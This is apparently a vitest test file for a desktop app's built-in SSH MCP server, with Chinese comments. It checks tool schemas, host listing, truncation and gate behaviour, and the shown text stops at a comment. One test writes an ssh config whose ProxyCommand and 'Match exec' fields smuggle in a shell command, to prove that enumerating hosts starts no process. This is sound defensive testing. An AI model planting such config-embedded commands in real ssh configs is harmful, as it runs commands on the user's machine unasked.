/**
 * 内置能力服务器 `ssh` —— 隔着**真的 MCP 协议**看它。
 *
 * 用 `InMemoryTransport.createLinkedPair()` + SDK 的 `Client` 驱动，而不是直接调处理函数：
 * 这台 server 的产出全都要过一遍协议层（工具声明、`structuredContent` 对 outputSchema 的校验、
 * 未知工具的错误形态、断开的传播），绕过协议就等于把要测的那一层测没了。
 *
 * 钉的是这几件事：
 *   85…87    **工具面**：无参工具显式只收空对象，annotations 如实声明 ——
 *            模型据此判断「这是不是一个可以随便调的工具」；
 *   88…94    **产出**：文本与 structuredContent 两份、空配置不是错误、人读行的格式、
 *            上限截断要**说出来**、以及每次调用现读配置（用户可能刚改过 ~/.ssh/config）；
 *   95…97    **边界**：未知工具是一条普通的错误结果而不是断连、主机枚举**绝不起进程**
 *            （`ssh -G` 会执行 `Match exec` 里的 shell 命令）、客户端断开会传到 server 侧的
 *            释放钩子上；
 *   98…126   **exec / disconnect**：别名的第二道复核、命令级安全门（客体与 opts 的契约、
 *            反馈 / 拒绝 / 灾难命令 / 没有输入面板）、询问卡片的路由键与目标机器、
 *            结果翻译（远端自己的退出码 vs ssh 连不上）、超时的取值与钳位、中止、
 *            状态条，以及会话释放今天的那个缺口；
 *   127…130  **传输类工具的工具面**：`sync` 探测到 rsync 才声明（两条分支各写死一份清单）、
 *            三份 annotations 与 schema、以及「工具面枚举确实探一次 rsync，且一个进程只探一次」
 *            —— 96 那句「枚举不起进程」只管主机别名那一侧；
 *   131…160  **传输类工具的门**：别名复核先于路径门、必填项、本地路径怎么解析（`..` 会折、
 *            `~` 不展开）、`enforcePath` 的模式与 opts 契约、内置的外部目录访问策略（会话目录内外）、
 *            询问的五种应答（deny / 无面板 / 取消 / 反馈 / 允许并记住）与卡片形状；
 *   161…170  **下发与 sync 独有的两道**：交给 sshCopy / sshSync 的形状、超时钳位、
 *            rsync 远端路径白名单、合成出来的那条 `rsync --server …` 过命令门
 *            （而 upload/download 刻意不过 —— 它们走 SFTP）；
 *   171…177  **传输结果的翻译**：四句 done、255 该不该翻、超时、其余非零、状态条；
 *   180…184  **没有 socket 就不读配置**：会话打开时的运行时快照（sshRuntimeStatuses）是异步的，会话名下
 *            没有 control socket 时直接回 `{}`、一次都不读 ~/.ssh/config；有才读，形状照旧；会话释放、
 *            状态条复核同理 —— 一条纯聊天会话的打开 / 关闭不该去碰用户的 ssh 配置（它可能 Include 了
 *            别的应用容器里的文件，读它会弹系统授权框、挂住主进程）；
 *   SG1      **交给命令门的中止信号**（exec / sync）：是这次请求自己的 —— 客户端取消它就落下
 *            （询问点的审查随之收尾），同会话里并发的另一次不受牵连。
 *   P2-07-10…19, 52  **调用身份**：`_meta` 的 taskId / conversationId 原样并进每道门的 opts（没带 / 不合法
 *            = 键不出现），主体经 scope 的 agentOf 按调用现认（认不出 = root）；按主体写的策略在同一份
 *            实例上逐次生效；不过门的工具不问身份；取消复查不变；两条会话各认各的。
 *
 * 另有一条装配期的对账：内置工厂表的键必须与迁移种下的那一行同名 —— 两边一旦对不上，
 * 会话里那台服务器会在建连的一瞬间抛「没注册」。
 */
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest'
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { existsSync } from 'node:fs'
import { createRequire } from 'node:module'
import { join } from 'node:path'
import { tmpdir } from 'node:os'
import { Client } from '@modelcontextprotocol/sdk/client/index.js'
import { InMemoryTransport } from '@modelcontextprotocol/sdk/inMemory.js'
import type { Transport } from '@modelcontextprotocol/sdk/shared/transport.js'
import type {
  AskInputRequest,
  InputRequest,
  InputResponse
} from '@shuvix/chat-protocol/types/inputRequest'
import {
  DEFAULT_MAX_BYTES,
  DEFAULT_MAX_LINES,
  formatSize,
  initShellParser,
  processToolOutput,
  type ExecSshClientPort,
  type SpillSink
} from '@shuvix/agent-runtime'
import {
  APP_SCHEMA_MIGRATIONS,
  type SshCredentialRecord,
  type SshCredentialSafeRecord
} from '@shuvix/app-storage'

// mock 路径按**测试文件**解析：被测模块在 services/builtinMcp/，测试在其 __tests__/ 下
const logged = vi.hoisted(() => ({ lines: [] as string[] }))

/**
 * 安全门后面是**真的**安全模块。
 *
 * mock 掉的只是 `getDesktopSecurityContext` 那条会拉起 Electron app 与整个 service 图的
 * 取用路径；门后仍是 `createSecurityContext` 本体，主体/环境/变量表按 toolContext 的生产
 * 形态复刻，内置策略一条不少。主体按每次 enforce 现认（Fx-MOCK，P2-07）：真的 `withCallAgent`
 * 拿 opts 里的 conversationId 经 ctx.agentOf 认人 —— 与生产 getDesktopSecurityContext 的 forCall
 * 同一个口径；认不出（没带、没接 agentOf、agentOf 回 undefined 或抛错）= root、没有档案名。换成「永远放行」的 stub 就等于在测那个 stub —— 而这一组问的
 * 恰恰是 exec 到底过没过那道门：**内置能力服务器相对第三方 server 的实质特权就是这一句**。
 */
const gate = vi.hoisted(() => ({
  /** enforceCommand 收到的实参 —— 契约就在这两个对象里 */
  calls: [] as Array<{ object: unknown; opts: unknown }>,
  /** enforcePath 收到的实参（传输类工具的本地那一侧走它） */
  pathCalls: [] as Array<{ mode: unknown; path: unknown; opts: unknown }>,
  /** 「允许并记住」落下来的授权（生产里写进会话权限表） */
  grants: [] as Array<{ mode: unknown; path: unknown }>,
  /** 这条会话的用户策略；空 = 只有内置那套 */
  policies: [] as unknown[],
  /** getDesktopSecurityContext 收到的 ctx（服务器有没有把 agentOf 交过来） */
  ctxs: [] as Array<Record<string, unknown>>,
  /** 置位 = 审查接缝记下每个询问事件、回 null（不作答，卡片照常给人） */
  recordEvents: false,
  events: [] as unknown[]
}))

vi.mock('../../toolContext', async () => {
  const { createSecurityContext, analyzeShellCommand } = await import('@shuvix/agent-runtime')
  const { withCallAgent } = await import('../../toolAgent')
  type Ctx = Parameters<typeof import('../../toolContext').getDesktopSecurityContext>[0]
  return {
    TOOL_ABORTED: 'Aborted',
    // 相对路径解析的锚点。**必须与上面 vars.workspace 是同一个值** —— 两者一旦分叉，
    // 「工作目录内的读不询问」这类断言就变成了在测两个不相干的常量
    resolveProjectConfig: () => ({ workingDirectory: '/ws' }),
    getDesktopSecurityContext: (ctx: Ctx) => {
      gate.ctxs.push(ctx as unknown as Record<string, unknown>)
      const realFor = (opts?: {
        conversationId?: number
      }): ReturnType<typeof createSecurityContext> => {
        const agent = withCallAgent(ctx, opts).agent ?? ctx.agent
        return createSecurityContext(
          {
            kind: 'agent',
            sessionId: ctx.sessionId,
            agentKind: agent?.kind ?? 'root',
            ...(agent?.profileName ? { profileName: agent.profileName } : {})
          },
          { host: 'desktop', platform: process.platform, workspaceDir: '/ws' },
          {
            host: 'desktop',
            pathSep: '/',
            getVars: () => ({
              workspace: '/ws',
              toolResultsBase: '/tool-results',
              skillsDirs: ['/skills'],
              knowledgeRoot: '/kb',
              knowledgeSessionDirs: [],
              home: '/home/u',
              botsDir: '/home/u/.shuvix/bots',
              builtinKnowledgeDir: '/opt/shuvix/Resources/knowledge',
              systemDirs: [],
              // 会话权限表（生产里由 services/acl 的 pathView 给）：工作目录 + 本会话的 tool_results
              // （还有会话 TMPDIR 与 artifacts，这里用不上），都可写 —— ask-on-external-path 在这以外的写才问
              aclRead: ['/ws', `/tool-results/${ctx.sessionId}`],
              aclWrite: ['/ws', `/tool-results/${ctx.sessionId}`]
            }),
            readBuiltinPolicyMd: INLINE_POLICY_MD,
            getUserPolicies: () => gate.policies as never,
            // 生产里这是 sessionAcl.grantPath（会话权限表）—— 「允许并记住」的唯一落点。
            // 抄一份下来，那颗复选框到底记住了**什么形状的条目**才看得见
            persistGrant: (mode: never, p: never) => void gate.grants.push({ mode, path: p }),
            shellParser: { ensureReady: async () => {}, analyze: analyzeShellCommand },
            // 询问通道由 scope 注入：缺席就是「这条会话没有输入面板」，fail-closed 用例靠它
            requestUserInput: ctx.requestUserInput,
            ...(gate.recordEvents
              ? {
                  onPermissionRequest: async (e: unknown) => {
                    gate.events.push(e)
                    return null
                  }
                }
              : {})
          }
        )
      }
      const real = realFor()
      return {
        ...real,
        enforceCommand: (object: never, opts: never) => {
          gate.calls.push({ object, opts })
          return realFor(opts).enforceCommand(object, opts)
        },
        // 与 enforceCommand 同样的包法：抄一份实参，门后仍是本体。
        // 传输类工具的本地那一侧走这道门，而它是否真的与本地读写同一条路
        // （ask-on-external-path / 沙箱照样生效）只有在真引擎后面才答得出来
        enforcePath: (mode: never, path: never, opts: never) => {
          gate.pathCalls.push({ mode, path, opts })
          return realFor(opts).enforcePath(mode, path, opts)
        }
      }
    }
  }
})
vi.mock('../../../utils/paths', async () => {
  const { isSafeWorkspaceId } = await import('@shuvix/chat-protocol/sessionWorkspace')
  return {
    buildSpawnEnv: () => ({}),
    isSafeSessionId: (id: string) => isSafeWorkspaceId(id)
  }
})
// 工厂表（../index）同时登记了 browser / database / chrome —— 它们的桌面接线会拉进 Electron 的浏览器
// 面板、凭据 DAO 与会话 DAO，这份测试只关心 ssh，也只核对工厂表的键，所以换成空工厂
vi.mock('../browserServer', () => ({ createDesktopBrowserMcpServerFactory: () => () => undefined }))
vi.mock('../databaseServer', () => ({
  createDatabaseMcpServerFactory: () => () => undefined,
  DATABASE_MCP_SERVER_NAME: 'database'
}))
vi.mock('../chromeServer', () => ({
  createChromeMcpServerFactory: () => () => undefined,
  CHROME_MCP_SERVER_NAME: 'chrome'
}))
vi.mock('../webSearchServer', () => ({
  createDesktopWebSearchMcpServerFactory: () => () => undefined
}))

/**
 * 连接层是假的 —— 这一组问的是 server 的判断，不是 ssh 的行为。
 *
 * 只换会真的起 ssh / scp / rsync 的那几个出口；`classifySshFailure` 与
 * `unsafeRemotePathReason` 走**原件** —— 「255 该不该翻译」和「哪些远端路径
 * rsync 会交给远端 shell」正是这两层要端到端回答的问题，换成假件就把要测的那一层测没了。
 */
const control = vi.hoisted(() => ({
  exec: [] as Array<Record<string, unknown>>,
  /** 下一次 sshExec 的应答；Error = 直接 reject（ssh 二进制不在等） */
  result: { stdout: '', stderr: '', exitCode: 0, timedOut: false } as
    | { stdout: string; stderr: string; exitCode: number; timedOut: boolean }
    | Error,
  /** sshCopy（scp）与 sshSync（rsync）各自收到的实参 */
  copy: [] as Array<Record<string, unknown>>,
  sync: [] as Array<Record<string, unknown>>,
  /** 下一次传输的应答；Error = 直接 reject */
  transfer: { stdout: '', stderr: '', exitCode: 0, timedOut: false } as
    | { stdout: string; stderr: string; exitCode: number; timedOut: boolean }
    | Error,
  /**
   * rsync 探测的覆写。缺省置位成布尔值，于是**除了那条专门问它的用例，
   * 谁也碰不到原件**——原件的 promise 是进程级缓存的，只让一条用例拥有它，
   * 「一个进程只探一次」才断言得起来（否则先跑的那条把缓存吃掉，后跑的看到零次）
   */
  rsync: true as boolean | undefined,
  disconnect: [] as Array<{ sessionId: string; alias: string }>,
  /** sshDisconnect 的返回值 = 「本来是否连着」 */
  wasConnected: true,
  /** sshConnectedAliases 眼里连着的别名 */
  connected: [] as string[],
  /** sshSessionHasSockets 的应答：缺省 = 「connected 非空」；用例可按会话覆写 */
  hasSockets: undefined as ((sessionId: string) => boolean) | undefined,
  hasSocketsCalls: [] as string[],
  closeSession: [] as Array<{ sessionId: string; aliases: string[] }>
}))

vi.mock('../sshControl', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../sshControl')>()
  const transfer = async (
    into: Array<Record<string, unknown>>,
    opts: Record<string, unknown>
  ): Promise<unknown> => {
    into.push(opts)
    if (control.transfer instanceof Error) throw control.transfer
    return control.transfer
  }
  return {
    ...actual,
    sshExec: async (opts: Record<string, unknown>) => {
      control.exec.push(opts)
      if (control.result instanceof Error) throw control.result
      return control.result
    },
    sshCopy: (opts: Record<string, unknown>) => transfer(control.copy, opts),
    sshSync: (opts: Record<string, unknown>) => transfer(control.sync, opts),
    rsyncAvailable: async () =>
      control.rsync === undefined ? actual.rsyncAvailable() : control.rsync,
    sshDisconnect: async (sessionId: string, alias: string) => {
      control.disconnect.push({ sessionId, alias })
      return control.wasConnected
    },
    sshConnectedAliases: (_sessionId: string, aliases: string[]) =>
      aliases.filter((a) => control.connected.includes(a)),
    sshSessionHasSockets: async (sessionId: string) => {
      control.hasSocketsCalls.push(sessionId)
      return control.hasSockets ? control.hasSockets(sessionId) : control.connected.length > 0
    },
    sshCloseSession: async (sessionId: string, aliases: string[]) => {
      control.closeSession.push({ sessionId, aliases })
      return 0
    }
  }
})
/**
 * 远端任务层（sshRemoteTasks）：缺省走原件 —— 没注入枢纽，hostMode 交回「静默直连」，于是上面那一大组
 * 直连用例照旧。`remote.mode` 一置位，这台主机就按它走（runner / direct / unreachable），runRemoteCommand 只记账、
 * 交回 `remote.outcome`；runner 本身的行为在 sshRemoteTasks.test 里对真 shell 测。
 */
const remote = vi.hoisted(() => ({
  mode: undefined as Record<string, unknown> | undefined,
  runs: [] as Array<Record<string, unknown>>,
  outcome: {
    kind: 'settled',
    output: '',
    exitCode: 0,
    reason: 'finished',
    status: 'done'
  } as Record<string, unknown>,
  running: 0
}))
vi.mock('../sshRemoteTasks', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../sshRemoteTasks')>()
  return {
    ...actual,
    hostMode: (opts: Parameters<typeof actual.hostMode>[0]) =>
      remote.mode ? Promise.resolve(remote.mode) : actual.hostMode(opts),
    runRemoteCommand: async (p: Record<string, unknown>) => {
      remote.runs.push(p)
      return remote.outcome
    },
    runningRemoteBackgroundCount: () => remote.running
  }
})
vi.mock('../../../logger', () => ({
  createLogger: () => ({
    debug: () => {},
    info: (m: string) => void logged.lines.push(m),
    warn: () => {},
    error: () => {}
  })
}))

/** 枚举走原件，只在外面套一层可数的壳：「这一下读没读配置」看它被调了几次 */
vi.mock('../sshConfig', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../sshConfig')>()
  return { ...actual, listSshHosts: vi.fn(actual.listSshHosts) }
})

/** 枚举阶段起进程 = 当场记一笔（今天根本不 import child_process，这是回归闸门） */
const cp = vi.hoisted(() => {
  const calls: string[] = []
  const rec =
    (name: string) =>
    (...args: unknown[]): never => {
      calls.push(`${name}(${String(args[0])})`)
      throw new Error(`ssh 别名枚举不该起进程：${name}`)
    }
  const api = {
    spawn: rec('spawn'),
    spawnSync: rec('spawnSync'),
    exec: rec('exec'),
    execSync: rec('execSync'),
    execFile: rec('execFile'),
    execFileSync: rec('execFileSync'),
    fork: rec('fork')
  }
  return { calls, factory: (): Record<string, unknown> => ({ ...api, default: api }) }
})
vi.mock('child_process', cp.factory)
vi.mock('node:child_process', cp.factory)

import { migrations } from '../../../dao/migrations'
import { BUILTIN_MCP_FACTORIES } from '../index'
import {
  createSshMcpServerFactory,
  sshRuntimeStatuses,
  type ManagedSshStorePort
} from '../sshServer'
import { listSshHosts } from '../sshConfig'
import type { DesktopBuiltinMcpScope } from '../types'
import {
  M1,
  M2,
  M3,
  SPAWN_E,
  SUBJ_E,
  SUBJ_R,
  SUBJ_ROOT0,
  SUBJ_WORK,
  makeAgentOf,
  metaOf,
  subjectOf
} from './callIdentityFixtures'
import { rsyncAvailable, CONTROL_PERSIST_MS } from '../sshControl'
import { createInlinePolicyMdReader } from '@shuvix/agent-runtime/security/builtinPolicies/inlineSources'
import { retiredPolicy } from '../../../../../../../packages/agent-runtime/src/security/__tests__/fixtures/retiredPolicies'
import { BUILTIN_MCP_PRESENTATIONS } from '@shuvix/chat-protocol/builtinMcpPresentations'

/** 内置策略 md 的构建期内联读取口（真实装配链要它；测试进程，不进桌面 bundle） */
const INLINE_POLICY_MD = createInlinePolicyMdReader()

// ─── 素材 ────────────────────────────────────────────────────────────────

const roots: string[] = []
let sshDir = ''
let configPath = ''

/**
 * 真 tree-sitter-bash —— 退役的 block-catastrophic-commands（SSHS-U-107 把它当作用户策略装回）读的是
 * **结构事实**，而「它在 ssh 通道上照样管用」正是这一组要端到端回答的问题。wasm 字节的定位同
 * shellParserService 的开发态分支（仓库根 node_modules，workspace hoist 后两个包都在那里）。
 */
beforeAll(async () => {
  const require = createRequire(import.meta.url)
  await initShellParser({
    runtime: new Uint8Array(readFileSync(require.resolve('web-tree-sitter/web-tree-sitter.wasm'))),
    grammar: new Uint8Array(readFileSync(require.resolve('tree-sitter-bash/tree-sitter-bash.wasm')))
  })
})

beforeEach(() => {
  const root = mkdtempSync(join(tmpdir(), 'shuvix-sshsrv-'))
  roots.push(root)
  sshDir = join(root, '.ssh')
  mkdirSync(sshDir, { recursive: true })
  configPath = join(sshDir, 'config')
  logged.lines.length = 0
  cp.calls.length = 0
  gate.calls.length = 0
  gate.pathCalls.length = 0
  gate.grants.length = 0
  gate.policies.length = 0
  gate.ctxs.length = 0
  gate.events.length = 0
  gate.recordEvents = false
  control.exec.length = 0
  control.copy.length = 0
  control.sync.length = 0
  control.disconnect.length = 0
  control.closeSession.length = 0
  control.connected.length = 0
  control.hasSockets = undefined
  control.hasSocketsCalls.length = 0
  vi.mocked(listSshHosts).mockClear()
  control.result = { stdout: '', stderr: '', exitCode: 0, timedOut: false }
  control.transfer = { stdout: '', stderr: '', exitCode: 0, timedOut: false }
  control.rsync = true
  control.wasConnected = true
})

afterAll(() => {
  for (const r of roots) rmSync(r, { recursive: true, force: true })
})

interface Session {
  client: Client
  clientTransport: Transport
  /** 这条会话弹出的询问卡片（安全门经 scope.requestUserInput 挂的那些） */
  asks: InputRequest[]
  /** 运行时状态条事件（连接状态 chip） */
  events: Array<Record<string, unknown>>
}

interface OpenOpts {
  sessionId?: string
  /** 询问应答；`null` = 这条会话没有输入面板（fail-closed 用例） */
  respond?: ((req: InputRequest) => Promise<InputResponse>) | null
  /** scope 上的 agentOf（P2-07：按对话认调用方）；缺省 = 宿主没接 */
  agentOf?: DesktopBuiltinMcpScope['agentOf']
}

/** 把一台 ssh server 接到一对真 InMemoryTransport 上，并连一个真 Client */
async function open(opts: OpenOpts = {}): Promise<Session> {
  const asks: InputRequest[] = []
  const events: Array<Record<string, unknown>> = []
  const respond =
    opts.respond === undefined
      ? async (): Promise<InputResponse> => ({ kind: 'ask', allowed: true })
      : opts.respond
  const [clientTransport, serverTransport] = InMemoryTransport.createLinkedPair()
  await createSshMcpServerFactory({ configPath })(
    {
      sessionId: opts.sessionId ?? 's1',
      requestUserInput: respond
        ? async (req: InputRequest): Promise<InputResponse> => {
            asks.push(req)
            return respond(req)
          }
        : undefined,
      emitChatEvent: (e) => void events.push(e as unknown as Record<string, unknown>),
      ...(opts.agentOf ? { agentOf: opts.agentOf } : {})
    },
    serverTransport
  )
  const client = new Client({ name: 'test', version: '0.0.0' })
  await client.connect(clientTransport)
  return { client, clientTransport, asks, events }
}

function writeConfig(text: string): void {
  writeFileSync(configPath, text)
}

interface ListHostsResult {
  content: Array<{ type: string; text?: string }>
  structuredContent?: {
    configPath: string
    total: number
    truncated: boolean
    hosts: Array<{ alias: string; hostname?: string; user?: string; port?: number }>
  }
  isError?: boolean
}

const call = async (client: Client, name = 'list-hosts'): Promise<ListHostsResult> =>
  (await client.callTool({ name, arguments: {} })) as unknown as ListHostsResult

/**
 * 等异步的收尾落定（释放钩子、到点复核都是 fire-and-forget 的 promise 链，中间有真 fs 读）。
 * 用 setImmediate 让出事件循环：SSHS-U-124b 只假了 setTimeout，这条路不受假时钟影响
 */
async function settle(cond: () => boolean, rounds = 500): Promise<void> {
  for (let i = 0; i < rounds && !cond(); i++) await new Promise((r) => setImmediate(r))
}

/**
 * 等到没有在路上的配置读为止。到点复核时几只定时器同时到期、各起一条异步链，只等「有事件了」会在
 * 第一条落定时就返回，另一条还在路上、落进下一段断言里。配置读是这些链里唯一的真 I/O：
 * 把它们全等完、再让出几轮跑完后续微任务，直到不再冒出新的读。
 */
async function quiesce(): Promise<void> {
  const results = (): Array<{ value: unknown }> => vi.mocked(listSshHosts).mock.results
  let seen = -1
  while (seen !== results().length) {
    seen = results().length
    await Promise.allSettled(results().map((r) => r.value))
    for (let i = 0; i < 5; i++) await new Promise((r) => setImmediate(r))
  }
}

const textOf = (r: ListHostsResult): string =>
  r.content
    .map((c) => c.text ?? '')
    .join('\n')
    .trim()

// ─── 工具面 ──────────────────────────────────────────────────────────────

describe('ssh 内置服务器的工具声明', () => {
  it('SSHS-U-127: sync 探测到 rsync 才声明 —— 两条分支各自写死一份清单', async () => {
    writeConfig('Host web\n')

    // 旧版这条用例把期望值**从实现读的同一个缓存里算出来**（`await rsyncAvailable()`），
    // 于是 sync 一行都不声明它也照样绿 —— 两个分支都得把清单逐字写下来才算断言
    control.rsync = true
    const full = (await (await open()).client.listTools()).tools.map((t) => t.name)
    expect(full).toEqual(['list-hosts', 'exec', 'upload', 'download', 'sync', 'disconnect'])
    // 界面那边的防冒名白名单（builtinMcpPresentations 的 ssh.toolNames）必须就是这份全集 ——
    // 名单漏一个，那个工具就在界面上丢了图标、标签、折叠摘要（exec 还丢了终端形态）
    expect([...BUILTIN_MCP_PRESENTATIONS.ssh.toolNames].sort()).toEqual([...full].sort())

    // 声明一个跑不起来的工具，只会让模型在上面反复撞墙（Windows 没有 rsync，
    // macOS 15 起换成了选项不全的 openrsync）
    control.rsync = false
    expect((await (await open()).client.listTools()).tools.map((t) => t.name)).toEqual([
      'list-hosts',
      'exec',
      'upload',
      'download',
      'disconnect'
    ])
  })

  it('SSHS-U-128: 三个传输工具的 annotations —— 只有幂等那一位三者不同', async () => {
    writeConfig('Host web\n')
    const { client } = await open()
    const tools = (await client.listTools()).tools
    const ann = (name: string): unknown => tools.find((t) => t.name === name)?.annotations

    // 传文件会覆盖目标 → destructive；同一次上传重跑一遍结果一样 → idempotent；
    // 远端是本进程之外的世界 → openWorld
    expect(ann('upload')).toMatchObject({
      readOnlyHint: false,
      destructiveHint: true,
      idempotentHint: true,
      openWorldHint: true
    })
    expect(ann('download')).toMatchObject({
      readOnlyHint: false,
      destructiveHint: true,
      idempotentHint: true,
      openWorldHint: true
    })
    // sync 不幂等：它照的是**当下**的目录树，两次之间源变了结果就变
    expect(ann('sync')).toMatchObject({
      readOnlyHint: false,
      destructiveHint: true,
      idempotentHint: false,
      openWorldHint: true
    })
  })

  it('SSHS-U-129: 三份入参 schema —— 必填项、direction 的枚举、只收声明过的键', async () => {
    writeConfig('Host web\n')
    const { client } = await open()
    const tools = (await client.listTools()).tools
    const schemaOf = (name: string): Record<string, unknown> =>
      tools.find((t) => t.name === name)!.inputSchema as unknown as Record<string, unknown>

    for (const name of ['upload', 'download']) {
      const s = schemaOf(name)
      expect(s.required).toEqual(['host', 'localPath', 'remotePath'])
      // 多一个键就报错，而不是静默忽略 —— 模型写错键名时要当场知道
      expect(s.additionalProperties).toBe(false)
      expect(Object.keys(s.properties as object)).toEqual([
        'host',
        'localPath',
        'remotePath',
        'timeout'
      ])
      // 方向由工具名定死，所以这两个工具不该声明它
      expect((s.properties as Record<string, unknown>).direction).toBeUndefined()
    }

    const sync = schemaOf('sync')
    // sync 一个工具两个方向，所以 direction 是必填而不是可选
    expect(sync.required).toEqual(['host', 'localPath', 'remotePath', 'direction'])
    expect(sync.additionalProperties).toBe(false)
    expect((sync.properties as Record<string, { enum?: unknown }>).direction.enum).toEqual([
      'up',
      'down'
    ])
  })

  it('SSHS-U-130: 枚举工具面会探一次 `rsync --version`，且一个进程只探这一次', async () => {
    writeConfig('Host web\n')
    // 这条是全文件唯一放原件出来的用例（见 control.rsync 的注）—— 探测的 promise
    // 是模块级缓存的，只让一条用例拥有它，「只探一次」才断言得起来
    control.rsync = undefined
    const { client } = await open()

    // SSHS-U-96 说的「枚举绝不起进程」只管**主机别名**那一侧（`ssh -G` 会执行
    // `Match exec` 里的 shell 命令）。工具面这一侧确实起一个进程，这里把它钉住：
    // 一次，而不是每次 listTools 一次 —— 一台机器上装没装 rsync 不会在运行期变
    await client.listTools()
    await client.listTools()
    await rsyncAvailable()

    expect(cp.calls).toEqual(['spawn(rsync)'])
    // 这个文件把 spawn 整个换成了「起进程就抛」，所以探测必然答 false 并被缓存下来 ——
    // 缓存的是**已落定的 promise**，于是后面的调用一个进程都不再起
    await expect(rsyncAvailable()).resolves.toBe(false)
    expect(cp.calls).toEqual(['spawn(rsync)'])
  })

  it('SSHS-U-86: 无参工具 —— 显式只接受空对象', async () => {
    writeConfig('')
    const { client } = await open()
    const [tool] = (await client.listTools()).tools

    expect(tool.inputSchema).toEqual({
      type: 'object',
      properties: {},
      additionalProperties: false
    })
  })

  it('SSHS-U-87: annotations 如实声明「只读、不破坏、幂等、封闭世界」', async () => {
    writeConfig('')
    const { client } = await open()
    const [tool] = (await client.listTools()).tools

    // 这四位是模型判断「要不要先问用户」的依据，写错一位的代价在别处看不出来
    expect(tool.annotations).toMatchObject({
      readOnlyHint: true,
      destructiveHint: false,
      idempotentHint: true,
      openWorldHint: false
    })
  })
})

// ─── 产出 ────────────────────────────────────────────────────────────────

describe('ssh 内置服务器的 list-hosts 产出', () => {
  it('SSHS-U-88: 文本与 structuredContent 两份都有', async () => {
    writeConfig('Host web\n  HostName 1.2.3.4\n')
    const { client } = await open()
    await client.listTools() // 先发现：之后 callTool 会拿 outputSchema 校验 structuredContent
    const result = await call(client)

    expect(result.isError).toBeFalsy()
    expect(result.structuredContent).toMatchObject({
      configPath,
      hosts: [{ alias: 'web', hostname: '1.2.3.4' }]
    })
    // 不读 structuredContent 的客户端也要能看懂 —— 规范要求带 outputSchema 的工具同时回文本
    expect(textOf(result)).toContain('web')
    expect(textOf(result)).toContain(configPath)
  })

  it('SSHS-U-89: 空配置不是错误，而是「去 ~/.ssh/config 里加一台」', async () => {
    const { client } = await open()
    const result = await call(client)

    expect(result.isError).toBeFalsy()
    expect(result.structuredContent?.hosts).toEqual([])
    expect(result.structuredContent?.total).toBe(0)
    // 这台 server 只能按别名寻址，所以空列表必须把下一步告诉用户，而不是干巴巴回一个空数组
    expect(textOf(result)).toContain('add a Host entry')
    expect(textOf(result)).toContain(configPath)
  })

  it('SSHS-U-90: 人读的一行是 `alias  →  user@hostname:port`', async () => {
    writeConfig('Host web\n  HostName 1.2.3.4\n  User bob\n  Port 2222\n')
    const { client } = await open()

    expect(textOf(await call(client))).toContain('web  →  bob@1.2.3.4:2222')
  })

  it('SSHS-U-91: 只写了别名的块，光秃秃地印出来（不留半截箭头）', async () => {
    writeConfig('Host bare\n')
    const { client } = await open()
    const lines = textOf(await call(client)).split('\n')

    expect(lines.some((l) => l.trim() === 'bare')).toBe(true)
    expect(textOf(await call(client))).not.toContain('→')
  })

  it('SSHS-U-92 / 93: 超过上限只回 200 条，并在文本与 structuredContent 里都说清楚', async () => {
    writeConfig(
      Array.from({ length: 250 }, (_, i) => `Host h${String(i).padStart(3, '0')}\n`).join('')
    )
    const { client } = await open()
    await client.listTools()
    const result = await call(client)

    expect(result.structuredContent?.hosts).toHaveLength(200)
    // 少了这一句，模型会以为自己看到了全部 —— 「配置里没有这台」的结论就是这么来的
    expect(textOf(result)).toContain('… 50 more not shown')
    expect(result.structuredContent).toMatchObject({ total: 250, truncated: true })
  })

  it('SSHS-U-93: 没被截断时 total 与 truncated 也如实回报', async () => {
    writeConfig('Host a\nHost b\n')
    const { client } = await open()
    await client.listTools()

    expect((await call(client)).structuredContent).toMatchObject({ total: 2, truncated: false })
  })

  it('SSHS-U-94: 每次调用现读配置 —— 用户可能刚改过 ~/.ssh/config', async () => {
    writeConfig('Host before\n')
    const { client } = await open()
    expect((await call(client)).structuredContent?.hosts.map((h) => h.alias)).toEqual(['before'])

    writeConfig('Host after\n')
    // 缓存在实例上只会让人困惑：改完配置要重启会话才看得到，没有任何道理
    expect((await call(client)).structuredContent?.hosts.map((h) => h.alias)).toEqual(['after'])
  })
})

// ─── 边界 ────────────────────────────────────────────────────────────────

describe('ssh 内置服务器的边界', () => {
  it('SSHS-U-95: 未知工具是一条普通的错误结果，连接照旧可用', async () => {
    writeConfig('Host web\n')
    const { client } = await open()

    const bad = await call(client, 'tunnel')
    expect(bad.isError).toBe(true)
    expect(textOf(bad)).toBe('Unknown tool: tunnel')

    // 不能把连接搞垮：模型试错一次就要重开一台 server，代价比错误本身大得多
    expect((await call(client)).structuredContent?.hosts.map((h) => h.alias)).toEqual(['web'])
  })

  it('SSHS-U-96: 配置里有 `Match exec` / `ProxyCommand` 也绝不起进程', async () => {
    const sentinel = join(sshDir, 'pwned')
    writeConfig(`Host web
  HostName 1.2.3.4
  ProxyCommand touch ${sentinel}
Match exec "touch ${sentinel}"
  User root
`)
    const { client } = await open()
    const result = await call(client)

    expect(cp.calls).toEqual([])
    expect(existsSync(sentinel)).toBe(false)
    expect(result.structuredContent?.hosts.map((h) => h.alias)).toEqual(['web'])
  })

  it('SSHS-U-97: 客户端断开传到 server 侧的释放钩子上', async () => {
    writeConfig('Host web\n')
    const { clientTransport } = await open({ sessionId: 's-close' })
    expect(logged.lines.some((l) => l.includes('ssh server ready session=s-close'))).toBe(true)

    await clientTransport.close()
    const closedLine = (): boolean =>
      logged.lines.some((l) => l.includes('ssh server closed session=s-close'))
    await settle(closedLine)

    // 「会话结束 → McpManager 关连接 → 这里释放」只有这一条路径：本轮没有要释放的东西，
    // 但钩子必须真的被调到，否则 exec 的 control socket 将来会静默泄漏
    expect(closedLine()).toBe(true)
  })
})

// ─── exec / disconnect ───────────────────────────────────────────────────
//
// exec 是这台服务器唯一有副作用的工具，它的产出因此不是「一段文本」而是四个判断：
// 这个别名是不是用户自己配的（两道复核）、这条命令过没过安全门（**内置服务器相对第三方
// server 的实质特权**）、回来的非零码是远端的意思还是 ssh 自己连不上、以及等多久算超时。
// 每一条都只有在错了之后才看得见：别名放松一格是本地任意命令执行，门漏一次是一条没人批准
// 的远端命令，翻译错一次是让 agent 拿着「认证失败」去改一台其实是命令返回 255 的机器。

/** exec 的一组齐全实参 —— 用例按需覆写其中一两个 */
